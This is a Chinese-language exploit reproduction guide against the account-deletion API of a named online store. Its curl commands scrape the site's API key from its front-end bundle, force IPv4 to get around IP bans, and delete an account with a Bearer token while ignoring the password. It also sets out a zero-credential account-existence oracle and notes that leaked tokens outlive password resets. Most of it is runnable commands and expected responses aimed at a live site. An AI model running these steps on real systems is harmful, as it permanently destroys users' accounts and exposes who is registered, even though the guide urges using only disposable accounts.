# POST /api/account/delete：持 Bearer 时完全跳过口令再认证 → 永久销毁账号

## 一、前置条件
- 目标为 hsagamestore.com 类自研商城：FastAPI 风格 `/api/*`，SPA 主包 `/simg/w2/web2.app.<hash>.js` 内明文 64 位 `X-API-Key`（**随构建轮换，必须现取，勿抄历史值**）。
- 一枚任意有效账号的 Bearer JWT（该站为无状态 HS256，`exp-iat ≈ 2592000s ≈ 30 天`；改密/重置口令都不吊销，见 kb#1331）。
- 知道目标账号的 `ident`：登录邮箱 或 Telegram ID。
- 出口必须**强制 IPv4 直连**：`curl -4 --noproxy '*'`，或 python `socket.getaddrinfo` 锁 `AF_INET` + `requests trust_env=False, proxies=None`。本机默认 IPv6 出口会被目标 IP 级封禁（`/api/app/send-otp` → 403/60B `{"message":"Access Denied. Your IP is permanently blocked."}`），看起来像全站不可用。
- 只打主站同源；**不要**打子站/第三方/CDN。

## 二、现取 X-API-Key + 三态基线（必须先做，否则无法排除边缘层伪造 200）
```bash
BASE=https://hsagamestore.com
JS=$(curl -sS -4 --noproxy '*' "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
curl -sS -4 --noproxy '*' "$BASE$JS" -o app.js
K=$(grep -oE '[0-9a-f]{64}' app.js | sort -u | head -1); echo "$K"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 基线①：业务真值
curl -sS -4 --noproxy '*' -A "$UA" -H "X-API-Key: $K" "$BASE/api/store-status" -w '\n%{http_code} %{size_download}\n'
#   期望 200 / 96B {"success":true,"closed":false,"reopen_at":0.0,"msg":"","balance":null,"now":...}
# 基线②：随机路径
curl -sS -4 --noproxy '*' -A "$UA" -H "X-API-Key: $K" "$BASE/api/zz-nope-71159x" -w '\n%{http_code} %{size_download}\n'
#   期望 404 / 22B {"detail":"Not Found"}
```
两态互异 ⇒ 后续 200 不是统一伪造。

## 三、静态契约（GET /delete-account，页面自证「有就带、没有照发」）
```javascript
var h = { "Content-Type": "application/json" };
try { var t = localStorage.getItem("app_token") || localStorage.getItem("web_token"); if (t) h.Authorization = "Bearer " + t; } catch (_) {}
fetch("/api/account/delete", { method:"POST", headers:h,
  body: JSON.stringify({ ident: ident, password: document.getElementById("pw").value }) })
```
body 只有 `ident` 与 `password` 两个字段；页面自身不阻止无凭据提交。页面文案写明 "This cannot be undone"。

## 四、无 Bearer 分支的两态基线（确立「口令校验本来是在位的」）
```bash
# ① 不存在的 ident
curl -sS -4 --noproxy '*' -A "$UA" -H "X-API-Key: $K" -H 'Content-Type: application/json' \
  -X POST "$BASE/api/account/delete" \
  -d '{"ident":"zz-no-such-user-71159@example.invalid","password":""}' -w '\n%{http_code} %{size_download}\n'
#   → 404 / 160B {"success":false,"message":"ဒီအကောင့် မတွေ့ပါ — Email (သို့) Telegram ID မှန်မမှန် စစ်ပါ"}

# ② 真实存在账号 + 错口令（不带 Authorization）
curl -sS -4 --noproxy '*' -A "$UA" -H "X-API-Key: $K" -H 'Content-Type: application/json' \
  -X POST "$BASE/api/account/delete" \
  -d '{"ident":"<自己账号的邮箱>","password":"WrongPass!71159zz"}' -w '\n%{http_code} %{size_download}\n'
#   → 401 / 72B {"success":false,"message":"Password မှားနေပါတယ်"}（口令确实被校验）
#   随后用正确口令 POST /api/app/login → 200，账号存活
```
⇒ 「404/160B（不存在）vs 401/72B（存在）」同时是**零凭据账号存在性预言机**：状态码 + 长度双唯一可分，无需 key 之外的任何凭据。

## 五、决定性一发（带 Bearer + 故意错误口令）
```bash
curl -sS -4 --noproxy '*' -A "$UA" \
  -H "X-API-Key: $K" -H 'Content-Type: application/json' \
  -H "Authorization: Bearer <A 账号的 access_token>" \
  -X POST "$BASE/api/account/delete" \
  -d '{"ident":"<A 账号自己的邮箱>","password":"WrongPass!71159zz"}' -w '\n%{http_code} %{size_download}\n'
```
期望（命中）：
```
HTTP 200 / 110B
{"success":true,"message":"အကောင့် ဖျက်ပြီးပါပြီ","user_id":649711889}
```
`user_id` 精确回吐被删账号的 id ⇒ 服务端按 Bearer 定位账号，`password` 从未被比对。

## 六、落地复核（不可省，否则无法排除「只是回显成功文案」）
```bash
curl -sS -4 --noproxy '*' -A "$UA" -H "X-API-Key: $K" -H 'Content-Type: application/json' \
  -X POST "$BASE/api/app/login" \
  -d '{"email":"<A 账号自己的邮箱>","password":"<正确口令>"}' -w '\n%{http_code} %{size_download}\n'
```
期望 `401 / 55B {"success":false,"message":"Invalid email or password"}`。
配合「删前同口令 200 且 /api/account/info 200」的前置基线，即可判定账号被真实、永久销毁（非软删除/非伪造）。

## 七、判据汇总
| 检查 | 漏洞成立 | 已修复 |
|---|---|---|
| 带 Bearer + 错误 password 调 /api/account/delete | 200 且回吐 user_id | 400/401 口令错误 |
| 删后用正确口令登录 | 401 Invalid email or password | 200 |
| 无 Bearer + 存在 ident + 错口令 | 401/72B | 仍需一致 |
| 无 Bearer + 不存在 ident | 404/160B | — |

## 八、失败时的常见原因
- **403 / 50B 或 60B**：① X-API-Key 抄错（历史转录里出现过 `554ccontrol channel597c` 这类污染串，用它恒 403/50B）→ 回前端主包现取；② 默认 IPv6 出口被 IP 级永久封禁 → 加 `-4` / 锁 `AF_INET`。
- **404 / 22B 出现在 account/delete**：路径变了或打到了别的域；先用 `/api/zz-<rand>` 复跑 404/22B 基线确认路由层正常。
- **200 但 user_id 与目标不一致**：说明服务端只认 token.sub，`ident` 被忽略 —— 这属于跨账号变体，需另做对照实验，不要直接当成本条结论。
- **401/72B 而不是 200**：确认 Authorization 头是否真的带上了（大小写、`Bearer ` 前缀、token 是否过期）。
- **删号前务必用一次性弃用账号**：本操作不可逆，绝不能打真实用户。

## 九、危害边界（如实标注，别夸大）
- **已证**：持任意有效会话（Bearer）时，只需知道 ident（邮箱或 Telegram ID）即可删号，无需口令、无需旧邮箱确认；口令被完全忽略。
- **未证**：`Bearer=A 的 token + ident=V 的邮箱` 这类跨账号归属变体当轮被限速墙挡住，未跑到 ⇒ 不要宣称「任何人可删任意账号」。
- **串联放大**（kb#1331）：该站 Bearer 是无状态 JWT（约 30 天），改密/重置口令都不吊销 ⇒ 一枚泄露 token 在受害者改密自救后仍能永久销毁其账号，受害者无自救手段。按 high 定级。